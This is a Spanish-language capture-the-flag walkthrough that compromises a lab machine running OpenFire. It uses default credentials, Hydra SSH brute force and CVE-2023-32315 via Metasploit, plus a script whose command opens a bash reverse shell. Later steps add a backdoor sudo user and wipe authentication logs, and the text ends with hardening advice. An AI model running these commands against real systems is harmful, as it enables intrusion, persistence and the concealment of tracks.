# 🚀 Explotación de Máquina Chocolatefire

![Nivel: Medio](https://img.shields.io/badge/Nivel-Medio-orange) ![Tema: OpenFire Exploitation + CVE-2023-32315](https://img.shields.io/badge/Tema-OpenFire%20Exploitation%20%2B%20CVE--2023--32315-red)

## **Descripción**
Este documento detalla la explotación completa de la máquina **Chocolatefire**, que incluye:
1. Enumeración de servicios y descubrimiento de OpenFire
2. Acceso inicial mediante credenciales por defecto
3. Fuerza bruta SSH para expansión de acceso
4. Explotación de CVE-2023-32315 para escalada a root

**Tiempo estimado**: 60-90 minutos  
**Dificultad**: Medio  
**CVEs explotados**: CVE-2023-32315

## **Índice**
1. [Reconocimiento](#reconocimiento)
2. [Acceso Inicial OpenFire](#acceso-inicial-openfire)
3. [Enumeración de Usuarios](#enumeración-de-usuarios)
4. [Fuerza Bruta SSH](#fuerza-bruta-ssh)
5. [Explotación CVE-2023-32315](#explotación-cve-2023-32315)
6. [Conclusión](#conclusión)

## **Reconocimiento**

### 1. Escaneo de Puertos
```bash
nmap -p- --open -sS -sC -sV --min-rate 5000 -n -vvv -Pn 172.17.0.2 -oN initial_scan.txt
```

**Resultados**:
- **Puerto 22/tcp**: SSH - OpenSSH
- **Puerto 9090/tcp**: OpenFire - Servidor XMPP/Jabber (versión vulnerable)

**Análisis de servicios**:
```bash
nmap -p 9090 -sV --script banner 172.17.0.2
```

## **Acceso Inicial OpenFire**

### 2. Identificación de OpenFire
- **Puerto 9090**: Interfaz web de administración de OpenFire
- **Credenciales por defecto**: `admin:admin`

### 3. Acceso al Panel de Administración
```bash
# Acceso via navegador web
http://172.17.0.2:9090
```

**Verificación de acceso**:
- Panel de control de OpenFire accesible
- Información de versión expuesta (vulnerable a CVE-2023-32315)

## **Enumeración de Usuarios**

### 4. Enumeración en OpenFire
**Desde el panel de administración**:
- Navegación a: **Users/Groups** → **User Summary**
- Usuario identificado: `chocolatechingon`

**Técnicas alternativas**:
```bash
# Fuerza bruta de usuarios via XMPP
xmpp-brute -h 172.17.0.2 -p 5222 -U /usr/share/wordlists/xato-net-10-million-usernames.txt
```

## **Fuerza Bruta SSH**

### 5. Ataque con Hydra
```bash
hydra -l chocolatechingon -P /usr/share/wordlists/rockyou.txt ssh://172.17.0.2 -f -vV -t 4 -W 3
```

**Parámetros optimizados**:
- `-t 4`: 4 conexiones paralelas
- `-W 3`: Timeout de 3 segundos
- `-f`: Parar al primer éxito

### 6. Conexión SSH
```bash
ssh chocolatechingon@172.17.0.2
```

**Enumeración inicial**:
```bash
whoami
id
uname -a
cat /etc/passwd
```

## **Explotación CVE-2023-32315**

### 7. Investigación de la Vulnerabilidad
**CVE-2023-32315**:
- **Tipo**: Auth Bypass + Remote Code Execution
- **Afected**: OpenFire versions 3.10.0 - 4.6.7
- **CVSS Score**: 9.8 (Critical)

### 8. Explotación con Metasploit
```bash
msfconsole
```

```msf
search CVE-2023-32315
use multi/http/openfire_auth_bypass_rce_cve_2023_32315
set RHOSTS 172.17.0.2
set RPORT 9090
set LHOST [TU_IP_KALI]
set LHOST [TU_PUERTO]
set TARGET 0
set PAYLOAD linux/x64/meterpreter/reverse_tcp
exploit
```

### 9. Configuración Manual (Alternativa)
**Si Metasploit no está disponible**:
```bash
# Descargar exploit manual
wget https://github.com/ignis-sec/CVE-2023-32315/raw/main/openfire_rce.py
python3 openfire_rce.py -t http://172.17.0.2:9090 -c "bash -i >& /dev/tcp/[TU_IP]/4444 0>&1"
```

### 10. Shell como Root
**Verificación de privilegios**:
```bash
whoami
# root
cat /etc/shadow
```

### 11. Flags del Sistema
```bash
# Buscar flags de usuario y root
find / -name user.txt -o -name root.txt -o -name proof.txt 2>/dev/null
cat /home/chocolatechingon/user.txt
cat /root/root.txt
```

## **Análisis Post-Explotación**

### 12. Persistencia y Limpieza
**Creación de backdoor**:
```bash
# Agregar usuario con privilegios
useradd -m -s /bin/bash -G sudo backupadmin
passwd backupadmin
```

**Eliminación de logs**:
```bash
# Limpiar logs de acceso
echo "" > /var/log/auth.log
echo "" > /var/log/openfire/access.log
```

## **Conclusión**

### ⚠️ **Vulnerabilidades Críticas Identificadas**
1. **Credenciales por defecto** en OpenFire
2. **CVE-2023-32315**: Auth Bypass + RCE crítico
3. **Contraseñas débiles** para usuario SSH
4. **Falta de hardening** en configuración de servicios

### 🛡️ **Recomendaciones de Seguridad**
- **Cambiar credenciales por defecto** inmediatamente después de la instalación
- **Actualizar OpenFire** a versión 4.7.0 o superior
- **Implementar políticas de contraseñas** robustas
- **Restringir acceso administrativo** por IP
- **Monitorear logs** de autenticación y acceso

### 🔧 **Técnicas Aplicadas**
1. **Enumeración de servicios** con Nmap
2. **Ataque a credenciales por defecto**
3. **Fuerza bruta dirigida** con Hydra
4. **Explotación de CVE crítico** con Metasploit
5. **Post-explotación** y mantenimiento de acceso

---

**Herramientas Utilizadas**:
- `nmap` - Escaneo de puertos
- `hydra` - Fuerza bruta SSH
- `metasploit` - Explotación de CVE
- `ssh` - Acceso remoto

**Referencias Críticas**:
- [CVE-2023-32315 Advisory](https://nvd.nist.gov/vuln/detail/CVE-2023-32315)
- [OpenFire Security Updates](https://www.igniterealtime.org/projects/openfire/security)
- [Metasploit Module Documentation](https://www.rapid7.com/db/modules/exploit/multi/http/openfire_auth_bypass_rce_cve_2023_32315/)

**Tags**: `#Chocolatefire #OpenFire #CVE-2023-32315 #Metasploit #Hydra #RCE #AuthBypass`

---

## **Lecciones Aprendidas**

### 📋 **Para Pentesters**:
- Las credenciales por defecto siguen siendo un vector común
- Los servicios de mensajería empresarial son objetivos valiosos
- Los CVEs recientes en software popular son altamente explotables

### 🎯 **Para Administradores**:
- Actualizar inmediatamente cuando se publiquen CVEs críticos
- Auditar regularmente las credenciales de sistemas
- Implementar segmentación de red para servicios administrativos

## **Comandos Críticos de Explotación**

### Reconocimiento
```bash
nmap -p- --open -sS -sC -sV --min-rate 5000 -n -vvv -Pn 172.17.0.2
```

### Fuerza Bruta SSH
```bash
hydra -l chocolatechingon -P /usr/share/wordlists/rockyou.txt ssh://172.17.0.2 -f -vV
```

### Explotación con Metasploit
```msf
use multi/http/openfire_auth_bypass_rce_cve_2023_32315
set RHOSTS 172.17.0.2
set LHOST [TU_IP]
exploit
```

### Búsqueda de Flags
```bash
find / -name user.txt -o -name root.txt 2>/dev/null | xargs cat
```
